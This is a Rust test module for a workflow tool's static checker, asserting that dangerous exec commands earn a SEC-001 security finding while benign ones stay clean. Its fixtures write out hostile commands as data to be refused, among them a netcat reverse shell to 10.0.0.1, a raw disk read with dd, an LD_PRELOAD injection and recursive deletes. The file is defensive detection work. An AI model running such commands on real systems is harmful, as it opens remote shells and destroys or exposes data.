// SPDX-License-Identifier: Apache-2.0
// Copyright (C) 2024-2026 SuperNovae Studio <contact@supernovae.studio>

//! The exec-floor finding, judged in [`nika_check_analyzer::exec_floor`] (below the
//! 25k prod-LOC wall, ADR-154) and re-exported here, beside the tests that read a report.

pub use nika_check_analyzer::exec_floor::ExecFloorFinding;
pub(crate) use nika_check_analyzer::exec_floor::scan;

#[cfg(test)]
mod tests {
    use crate::check;
    use nika_check_analyzer::exec_floor::EXEC_FLOOR_CODE;
    use nika_schema::parser::{ParseMode, parse};
    use nika_schema::source::FileId;

    fn report(yaml: &str) -> crate::CheckReport {
        check(&parse(yaml, FileId::new(0), ParseMode::Strict).expect("fixture parses"))
    }

    fn exec_wf(command_yaml: &str) -> String {
        format!(
            "nika: w\npermits:\n  exec: true\ntasks:\n  t:\n    exec: {{ command: {command_yaml} }}\n"
        )
    }

    fn floor_findings(yaml: &str) -> Vec<crate::ExecFloorFinding> {
        report(yaml).exec_floor_findings
    }

    #[test]
    fn script_file_repair_requires_both_program_and_read_grants() {
        let body =
            "nika: script-repair\ntasks:\n  work:\n    exec: { command: [sh, ./worker.sh] }\n";
        for grants in ["  exec: [sh]\n", "  fs: { read: [./worker.sh] }\n"] {
            let refused = report(&format!("{body}permits:\n{grants}"));
            assert!(
                !refused.is_clean(),
                "a partial script repair is not sufficient"
            );
            assert!(
                refused
                    .findings
                    .iter()
                    .any(|f| f.code.as_deref() == Some("NIKA-SEC-004"))
            );
        }
        let repaired = report(&format!(
            "{body}permits:\n  exec: [sh]\n  fs: {{ read: [./worker.sh] }}\n"
        ));
        assert!(repaired.is_clean(), "{:?}", repaired.findings);
        assert!(repaired.exec_floor_findings.is_empty());
    }

    /// THE issue's repro (#605): `["bash", "-c", "echo hello"]` checked
    /// GREEN while the run refused it with NIKA-SEC-001. The check now
    /// refuses too — a finding, not a hint.
    #[test]
    fn the_issues_repro_is_a_sec001_finding() {
        // The issue's exact shape (map-form tasks · capture: stdout):
        let r = report(
            "nika: sec001-repro\npermits:\n  exec: [\"bash\"]\ntasks:\n  inline:\n    exec:\n      capture: stdout\n      command: [\"bash\", \"-c\", \"echo hello\"]\n",
        );
        assert!(
            !r.is_clean(),
            "the repro must not check clean (exit 2): {:#?}",
            r.findings
        );
        let hit = r
            .findings
            .iter()
            .find(|f| f.kind == "exec_floor")
            .expect("the exec-floor row in findings[]");
        assert_eq!(hit.code.as_deref(), Some("NIKA-SEC-001"));
        assert_eq!(
            hit.docs_url.as_deref(),
            Some("https://nika.sh/language/errors/NIKA-SEC-001")
        );
        assert_eq!(hit.task.as_deref(), Some("inline"));
        assert!(hit.message.contains("bash"), "{}", hit.message);
        assert!(
            hit.message.contains("script file"),
            "the real route is taught: {}",
            hit.message
        );
        assert!(hit.message.contains("permits.exec"), "{}", hit.message);
        assert!(hit.message.contains("permits.fs.read"), "{}", hit.message);
        // N-6 · the phantom-route pin: `pre_validated` is the kernel's
        // internal wire flag, never authorable — a finding may only teach
        // a field an author can write.
        assert!(
            !hit.message.contains("pre_validated"),
            "a finding may only teach a field an author can write: {}",
            hit.message
        );
    }

    /// The benign negative: `["echo", "hi"]` — no eval flag — stays green.
    #[test]
    fn a_benign_argv_stays_green() {
        let r = report(&exec_wf("[\"echo\", \"hi\"]"));
        assert!(
            r.is_clean(),
            "a benign argv must stay clean: {:#?}",
            r.findings
        );
        assert!(r.exec_floor_findings.is_empty());
    }

    /// The issue's « why it bites »: an `on_error: { skip: true }` leg
    /// swallows the runtime refusal as SKIP — the static finding is what
    /// prevents the class, and it fires regardless of the recovery shape.
    #[test]
    fn on_error_skip_does_not_swallow_the_static_finding() {
        let r = report(
            "nika: w\npermits:\n  exec: true\ntasks:\n  t:\n    on_error: { skip: true }\n    exec: { command: [\"bash\", \"-c\", \"echo hi\"] }\n",
        );
        assert_eq!(
            r.exec_floor_findings.len(),
            1,
            "the finding fires under skip:true — the run would have hidden it: {:#?}",
            r.findings
        );
        assert!(!r.is_clean());
    }

    /// The whole floor is judged, not only the eval class: a dangerous
    /// PROGRAM (`sudo`), `nc -e`, and `dd if=` are SEC-001 findings too —
    /// the same argv the runtime's `check_argv` refuses.
    #[test]
    fn the_whole_argv_floor_is_judged() {
        for command in [
            "[\"sudo\", \"ls\"]",
            "[\"nc\", \"-e\", \"/bin/sh\", \"10.0.0.1\", \"4444\"]",
            "[\"dd\", \"if=/dev/sda\", \"of=/dev/null\"]",
            "[\"env\", \"LD_PRELOAD=/tmp/x.so\", \"cat\"]",
        ] {
            let findings = floor_findings(&exec_wf(command));
            assert_eq!(
                findings.len(),
                1,
                "{command} must earn the SEC-001 finding: {findings:?}"
            );
            assert_eq!(findings[0].wire_code(), "NIKA-SEC-001");
        }
    }

    /// The spec corpus case `envelope/sec-exec-blocklist-rm-rf`: a literal
    /// recursive delete of an absolute path is the run's SEC-001 refusal,
    /// so it is the check's finding too, with a repair an author can write.
    /// A delete inside the working directory stays green.
    #[test]
    fn a_recursive_delete_outside_the_working_directory_is_a_finding() {
        let findings = floor_findings(&exec_wf(
            "[\"rm\", \"-rf\", \"/tmp/nonexistent-xyz-nika-test\"]",
        ));
        assert_eq!(findings.len(), 1, "{findings:?}");
        assert_eq!(findings[0].wire_code(), "NIKA-SEC-001");
        assert!(
            findings[0]
                .detail
                .contains("/tmp/nonexistent-xyz-nika-test")
        );
        assert!(
            findings[0].fix.contains("nika:remove_file"),
            "{}",
            findings[0].fix
        );
        assert!(findings[0].fix.contains("cwd:"), "{}", findings[0].fix);

        for inside in [
            "[\"rm\", \"-rf\", \"build\"]",
            "[\"find\", \".\", \"-delete\"]",
        ] {
            let r = report(&exec_wf(inside));
            assert!(
                r.exec_floor_findings.is_empty(),
                "{inside}: {:#?}",
                r.findings
            );
        }
    }

    /// The per-interpreter map: node `-c` is a syntax CHECK (allowed),
    /// `sh -e` is errexit (allowed), deno `eval` is a SUBCOMMAND the flag
    /// scan never sees (refused) — one predicate, no over/under-refusal.
    #[test]
    fn the_per_interpreter_table_is_the_runtime_one() {
        assert!(floor_findings(&exec_wf("[\"node\", \"-c\", \"server.js\"]")).is_empty());
        assert!(floor_findings(&exec_wf("[\"sh\", \"-e\", \"deploy.sh\"]")).is_empty());
        assert_eq!(
            floor_findings(&exec_wf("[\"deno\", \"eval\", \"Deno.exit(1)\"]")).len(),
            1,
            "the eval subcommand refuses"
        );
        assert_eq!(
            floor_findings(&exec_wf(
                "[\"python3\", \"-X\", \"faulthandler\", \"-c\", \"x\"]"
            ))
            .len(),
            1,
            "a value flag does not hide the eval flag after it"
        );
        assert!(
            floor_findings(&exec_wf(
                "[\"python3\", \"-m\", \"unittest\", \"discover\", \"tests\", \"-p\", \"test_*.py\"]"
            ))
            .is_empty(),
            "the module handoff cuts the scan (P0-13's false-positive fixture)"
        );
    }

    /// Interpreters on SCRIPT FILES stay silent — the eval floor only
    /// judges the interpreter's own argv, before the script positional.
    #[test]
    fn script_files_stay_silent() {
        for command in [
            "[\"python3\", \"app.py\", \"-p\", \"8080\"]",
            "[\"node\", \"server.js\"]",
            "[\"bash\", \"deploy.sh\", \"prod\"]",
            "[\"make\", \"build\"]",
        ] {
            let findings = floor_findings(&exec_wf(command));
            assert!(
                findings.is_empty(),
                "{command} must stay silent: {findings:?}"
            );
        }
    }

    /// A templated program or argument makes NO claim — the runtime
    /// re-judges the interpolated argv pre-spawn (SEC-001 there); the
    /// check stays silent rather than guess.
    #[test]
    fn templated_argv_makes_no_claim() {
        for command in [
            "[\"${{ inputs.tool }}\", \"-p\", \"1+1\"]",
            "[\"node\", \"-p\", \"${{ inputs.code }}\"]",
            "[\"node\", \"${{ inputs.flag }}\", \"1+1\"]",
        ] {
            let findings = floor_findings(&exec_wf(command));
            assert!(
                findings.is_empty(),
                "{command} makes no static claim: {findings:?}"
            );
        }
    }

    /// The SHELL form stays silent: the runtime judges the joined string
    /// at run time (a different scan, over the interpolated text) — the
    /// static lane makes no argv-floor claim there.
    #[test]
    fn the_shell_form_makes_no_argv_floor_claim() {
        let r = report(
            "nika: w\npermits:\n  exec: true\ntasks:\n  t:\n    exec: { shell: \"node -p 1+1\" }\n",
        );
        assert!(
            r.exec_floor_findings.is_empty(),
            "no lie in the refusal direction: {:?}",
            r.exec_floor_findings
        );
    }

    /// The program's PATH prefix does not hide the interpreter (the
    /// predicate basenames `command[0]` — NFKC fold included, the case the
    /// old hand-mirror under-claimed on).
    #[test]
    fn a_pathed_interpreter_is_still_judged() {
        let findings = floor_findings(&exec_wf("[\"/usr/bin/python3\", \"-c\", \"import os\"]"));
        assert_eq!(findings.len(), 1, "the basename is judged: {findings:?}");
    }

    /// The emitted⊆registered ratchet, exec-floor tier (the
    /// `permit_taint.rs` pattern): the wire code this lane stamps must
    /// exist in the vendored canon registry — an unregistered refusal
    /// 404s the `docs_url` every finding carries.
    #[test]
    fn the_exec_floor_code_is_registered_in_the_canon() {
        let registered: std::collections::BTreeSet<String> = nika_pack::error_codes()
            .into_iter()
            .map(|row| row.code.to_string())
            .collect();
        assert!(
            registered.contains(EXEC_FLOOR_CODE),
            "`{EXEC_FLOOR_CODE}` is not in the canon registry (spec/05-errors.md SSOT)"
        );
    }
}
